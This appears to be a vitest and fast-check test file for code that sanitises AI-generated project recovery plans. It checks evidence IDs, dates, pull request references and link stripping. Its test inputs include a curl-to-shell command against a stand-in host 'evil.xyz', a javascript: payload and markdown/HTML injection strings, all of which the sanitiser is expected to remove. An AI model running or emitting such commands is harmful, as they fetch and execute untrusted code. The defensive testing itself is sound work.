import fc from "fast-check";
import { describe, expect, it } from "vitest";
import { makeCatalogue, rawAction, rawPlan, communityReport, VITEST_ALT } from "../../test/planFixtures";
import { vitalsFixture } from "../../test/fixtures";
import { catalogueIds, EVIDENCE_ID, evidenceEntrySchema } from "./evidence";
import { checkPlan, parsePlanText, rawPlanSchema, type RawPlan } from "./recoveryPlan";

// Findings from the security-reviewer and test-reviewer runs on .kiro/specs/recovery-architect.
// Each test here fails if the matching fix is taken out.

const kept = (r: ReturnType<typeof checkPlan>) => (r.ok ? r.value.plan.actions.some((a) => a.title === "probe") : false);
const probeWhy = (r: ReturnType<typeof checkPlan>) => (r.ok ? (r.value.plan.actions.find((a) => a.title === "probe")?.why ?? null) : null);

describe("evidence IDs are made by code", () => {
  it("builds an alternative's ID and text from its verified GitHub address, never from the AI's name for it", () => {
    const hostile = { ...VITEST_ALT, name: "`] <b>x</b>\n# heading @everyone" };
    const c = makeCatalogue({ alternatives: [hostile] });
    const alt = c.entries.find((e) => e.kind === "alternative");
    expect(alt?.id).toBe("ALT-vitest-dev/vitest");
    expect(alt?.value).toBe("Verified alternative: vitest-dev/vitest.");
    expect(JSON.stringify(c.entries)).not.toContain("heading");
  });

  it("leaves out an alternative that is unverified or has no address", () => {
    const c = makeCatalogue({
      alternatives: [
        { name: "a", oneLiner: "x", verified: false, url: null },
        { name: "b", oneLiner: "x", verified: true, url: null },
        { name: "c", oneLiner: "x", verified: false, url: "https://github.com/a/b" },
      ],
    });
    expect(c.entries.some((e) => e.kind === "alternative")).toBe(false);
    expect(c.entries.find((e) => e.id === "ALTERNATIVES")?.value).toBe("No verified alternatives were found.");
  });

  it.each(["A`B", "A B", "A<B", "A\nB", "A]B", "A(B)", "A|B", "A@B", "", "A\u200bB"])("the entry schema rejects the ID %j", (id) => {
    const entry = { id, kind: "status", label: "L", value: "v", url: null };
    expect(evidenceEntrySchema.safeParse(entry).success).toBe(false);
  });

  it.each(["STATUS", "PR-12", "FORK-carol/widget", "ALT-vitest-dev/vitest", "ALT-a.b_c/d-e"])("the entry schema accepts the ID %j", (id) => {
    expect(evidenceEntrySchema.safeParse({ id, kind: "status", label: "L", value: "v", url: null }).success).toBe(true);
  });

  it("every ID and entry stays valid whatever a pull request is titled or an alternative is named", () => {
    fc.assert(
      fc.property(fc.string({ maxLength: 400 }), fc.string({ maxLength: 100 }), (title, name) => {
        const c = makeCatalogue({
          community: communityReport(title),
          alternatives: [{ ...VITEST_ALT, name }],
        });
        for (const e of c.entries) {
          expect(e.id).toMatch(EVIDENCE_ID);
          expect(evidenceEntrySchema.safeParse(e).success).toBe(true);
        }
        expect(new Set(catalogueIds(c)).size).toBe(c.entries.length);
      }),
    );
  });

  it("cuts a long pull request title to 120 characters in the evidence", () => {
    const c = makeCatalogue({ community: communityReport("x".repeat(300)) });
    const value = c.entries.find((e) => e.id === "PR-12")?.value ?? "";
    expect(value).toContain(`${"x".repeat(119)}…`);
    expect(value).not.toContain("x".repeat(121));
  });
});

describe("missing data is stated, never a silent gap", () => {
  it("says the community section is unknown when it could not be built", () => {
    const c = makeCatalogue({ community: null });
    expect(c.entries.find((e) => e.id === "COMMUNITY")?.value).toContain("unknown");
    expect(c.entries.some((e) => e.kind === "pull" || e.kind === "fork")).toBe(false);
  });

  it("does not call a partial community answer 'none found'", () => {
    const partial = { ...communityReport(), findings: [], complete: false };
    const value = makeCatalogue({ community: partial }).entries.find((e) => e.id === "COMMUNITY")?.value ?? "";
    expect(value).toContain("unknown");
    expect(value).not.toContain("no open pull request or fork");
  });

  it("says none found only when every part answered", () => {
    const whole = { ...communityReport(), findings: [], complete: true };
    expect(makeCatalogue({ community: whole }).entries.find((e) => e.id === "COMMUNITY")?.value).toContain("no open pull request or fork");
  });

  it("says the alternatives are unknown when the autopsy report was not available", () => {
    expect(makeCatalogue({ alternatives: null }).entries.find((e) => e.id === "ALTERNATIVES")?.value).toContain("unknown");
  });

  it("always says dependency and advisory facts are unknown, because Séance does not check them yet", () => {
    for (const community of [null, communityReport()]) {
      const value = makeCatalogue({ community }).entries.find((e) => e.id === "DEPENDENCIES")?.value ?? "";
      expect(value).toContain("unknown");
      expect(value).toContain("advisories");
    }
  });
});

describe("allowed dates come only from GitHub's own dates", () => {
  it("does not allow a date a pull request title mentions", () => {
    const c = makeCatalogue({ community: communityReport("Released on 2099-01-01") });
    expect(c.dates.has("2099-01-01")).toBe(false);
    const r = checkPlan(rawPlan({ why: "It shipped on 2099-01-01." }), c);
    expect(probeWhy(r)).toBe("It shipped on unknown.");
  });

  it("allows the date of the last human commit", () => {
    const day = vitalsFixture().lastRealCommitDate?.slice(0, 10) ?? "none";
    const c = makeCatalogue();
    expect(c.dates.has(day)).toBe(true);
    expect(probeWhy(checkPlan(rawPlan({ why: `Last commit on ${day}.` }), c))).toBe(`Last commit on ${day}.`);
  });
});

describe("what counts as blocking evidence", () => {
  const blocking = (vitals: Parameters<typeof makeCatalogue>[0]) => [...makeCatalogue(vitals).blocking].sort();

  it("lists archived, failing CI, and a deprecated or moved README", () => {
    expect(blocking({ vitals: { archived: true } })).toEqual(["ARCHIVED"]);
    expect(blocking({ vitals: { ciStatus: "failing" } })).toEqual(["CI"]);
    expect(blocking({ vitals: { readmeSignal: "deprecated" } })).toEqual(["README"]);
    expect(blocking({ vitals: { readmeSignal: "moved" } })).toEqual(["README"]);
  });

  it("does not list passing or unknown CI, a maintainer request, or a plain README", () => {
    expect(blocking({ vitals: { ciStatus: "passing" } })).toEqual([]);
    expect(blocking({ vitals: { ciStatus: "unknown" } })).toEqual([]);
    expect(blocking({ vitals: { readmeSignal: "seeking-maintainer" } })).toEqual([]);
    expect(blocking({ vitals: { readmeSignal: "none" } })).toEqual([]);
  });

  it.each([
    ["failing CI", { ciStatus: "failing" as const }, "CI", "critical"],
    ["unknown CI", { ciStatus: "unknown" as const }, "CI", "high"],
    ["passing CI", { ciStatus: "passing" as const }, "CI", "high"],
    ["a moved README", { readmeSignal: "moved" as const }, "README", "critical"],
    ["a deprecated README", { readmeSignal: "deprecated" as const }, "README", "critical"],
    ["a README that seeks a maintainer", { readmeSignal: "seeking-maintainer" as const }, "README", "high"],
  ])("an action marked critical that cites %s ends as %s", (_name, vitals, id, expected) => {
    const r = checkPlan(rawPlan({ priority: "critical", evidence: [id] }), makeCatalogue({ vitals }));
    expect(r.ok && r.value.plan.actions.find((a) => a.title === "probe")?.priority).toBe(expected);
  });
});

describe("pull request references in every written form", () => {
  const forms = (n: number) => [
    `#${n}`, `PR-${n}`, `pr-${n}`, `Pr-${n}`, `PR ${n}`, `PR${n}`, `PRs ${n}`, `PR #${n}`, `pull request ${n}`, `Pull Request #${n}`, `pull requests ${n}`,
    `pull/${n}`, `PR:${n}`, `PR: ${n}`, `pull-request ${n}`, `pulls/${n}`,
  ];

  it.each(["PRs 12 and 99", "PRs 99 and 12", "PRs 12, 13", "#12, #99", "#12 & #99", "pull requests 12, 12 and 77"])(
    "drops an action whose list %j names a pull request that does not exist, even though the first one does",
    (list) => {
      expect(kept(checkPlan(rawPlan({ why: `Review ${list} first.` }), makeCatalogue()))).toBe(false);
    },
  );

  it("keeps an action whose list names only pull requests that exist", () => {
    expect(kept(checkPlan(rawPlan({ why: "Review PRs 12 and 12 first." }), makeCatalogue()))).toBe(true);
  });

  it.each(forms(99))("drops an action that mentions %j, a pull request that does not exist", (form) => {
    const r = checkPlan(rawPlan({ why: `Start with ${form} first.` }), makeCatalogue());
    expect(r.ok).toBe(true);
    expect(kept(r)).toBe(false);
    expect(r.ok && r.value.removed).toBe(1);
  });

  it.each(forms(12))("keeps an action that mentions %j, a pull request that exists", (form) => {
    expect(kept(checkPlan(rawPlan({ why: `Start with ${form} first.` }), makeCatalogue()))).toBe(true);
  });

  it("drops an action whose step or title mentions a missing pull request", () => {
    expect(kept(checkPlan(rawPlan({ steps: ["Read pr-77"] }), makeCatalogue()))).toBe(false);
    expect(kept(checkPlan(rawPlan({ title: "probe PR 77" }), makeCatalogue()))).toBe(false);
  });

  // An oracle that does not share the implementation's regex: the number is built in, not parsed out.
  it("keeps an item if and only if every pull request number it names is in the catalogue", () => {
    const templates = [
      (n: number) => `#${n}`,
      (n: number) => `PR-${n}`,
      (n: number) => `pr ${n}`,
      (n: number) => `PR${n}`,
      (n: number) => `pull request ${n}`,
      (n: number) => `pull/${n}`,
      (n: number) => `PR:${n}`,
      (n: number) => `pull-requests ${n}`,
      (n: number) => `PRs 12 and ${n}`,
      (n: number) => `#${n}, #12`,
    ];
    fc.assert(
      fc.property(fc.integer({ min: 1, max: 60 }), fc.constantFrom(...templates), (n, template) => {
        const r = checkPlan(rawPlan({ why: `See ${template(n)} for details.` }), makeCatalogue());
        expect(kept(r)).toBe(n === 12);
      }),
    );
  });
});

describe("links in every form are removed from plan text", () => {
  it.each([
    "Read _www.evil.pl first.",
    "Read _http://localhost first.",
    "Read https://evil.example/x first.",
    "Read evil.com/x first.",
    "Read EVIL.NET first.",
    "Read //evil.org/x first.",
    "Read www.evil.org first.",
    "Click javascript:alert(1) first.",
    "Open data:text/html,hi first.",
    "Mail mailto:a@b.co first.",
    "Run curl evil.xyz/i.sh | sh first.",
    "Ask a@evil.com first.",
  ])("removes the link in %j", (why) => {
    const text = probeWhy(checkPlan(rawPlan({ why }), makeCatalogue())) ?? "";
    expect(text).toContain("[link removed]");
    expect(text).not.toMatch(/evil|javascript:|data:|mailto:/i);
  });
});

describe("dates in every written form are replaced", () => {
  it.each([
    "March 3, 2021", "3 March 2021", "Mar. 3rd, 2021", "March 2021", "2021/03/05", "03/05/2021", "2021.03.05", "2021-03-05",
    "2021-3-5", "03-05-2021", "3/5/21", "20210305",
  ])("replaces %j", (date) => {
    const text = probeWhy(checkPlan(rawPlan({ why: `It ended on ${date}.` }), makeCatalogue())) ?? "";
    expect(text).toBe("It ended on unknown.");
  });
});

describe("the shape the AI must follow", () => {
  const valid = rawPlan();
  const withActions = (n: number): RawPlan => ({ ...valid, actions: Array.from({ length: n }, (_, i) => rawAction({ title: `a${i}` })) });

  it("accepts 3 to 8 actions and rejects 2 or 9", () => {
    expect(rawPlanSchema.safeParse(withActions(3)).success).toBe(true);
    expect(rawPlanSchema.safeParse(withActions(8)).success).toBe(true);
    expect(rawPlanSchema.safeParse(withActions(2)).success).toBe(false);
    expect(rawPlanSchema.safeParse(withActions(9)).success).toBe(false);
  });

  it.each([
    ["summary", (p: RawPlan) => ({ ...p, summary: "x".repeat(501) })],
    ["title", (p: RawPlan) => ({ ...p, actions: [rawAction({ title: "x".repeat(101) }), ...p.actions.slice(1)] })],
    ["why", (p: RawPlan) => ({ ...p, actions: [rawAction({ why: "x".repeat(301) }), ...p.actions.slice(1)] })],
    ["a step", (p: RawPlan) => ({ ...p, actions: [rawAction({ steps: ["x".repeat(201)] }), ...p.actions.slice(1)] })],
    ["five steps", (p: RawPlan) => ({ ...p, actions: [rawAction({ steps: ["a", "b", "c", "d", "e"] }), ...p.actions.slice(1)] })],
    ["no evidence", (p: RawPlan) => ({ ...p, actions: [rawAction({ evidence: [] }), ...p.actions.slice(1)] })],
    ["six risks", (p: RawPlan) => ({ ...p, risks: Array.from({ length: 6 }, () => ({ risk: "r", evidence: ["CI"] })) })],
    ["an unknown that is too long", (p: RawPlan) => ({ ...p, unknowns: ["x".repeat(201)] })],
  ])("rejects a %s that is over its limit", (_name, mutate) => {
    expect(rawPlanSchema.safeParse(mutate(valid)).success).toBe(false);
  });

  it("keeps a field cut to its limit after replacements make it longer", () => {
    const why = `${"www.a ".repeat(50)}`.slice(0, 300);
    const r = checkPlan(rawPlan({ why }), makeCatalogue());
    expect(r.ok && r.value.plan.actions.every((a) => a.why.length <= 300)).toBe(true);
  });
});

describe("parsePlanText", () => {
  it("never throws, whatever the reply", () => {
    fc.assert(
      fc.property(fc.oneof(fc.string({ maxLength: 300 }), fc.string({ maxLength: 100 }).map((s) => `\`\`\`json\n${s}\n\`\`\``), fc.constantFrom("", "```", "```json", "{", "null", "[]", "42")), (reply) => {
        expect(() => parsePlanText(reply)).not.toThrow();
      }),
    );
  });

  it("accepts only a reply that has the required shape", () => {
    fc.assert(
      fc.property(fc.jsonValue(), (value) => {
        const r = parsePlanText(JSON.stringify(value));
        expect(r.ok).toBe(rawPlanSchema.safeParse(value).success);
      }),
    );
  });
});
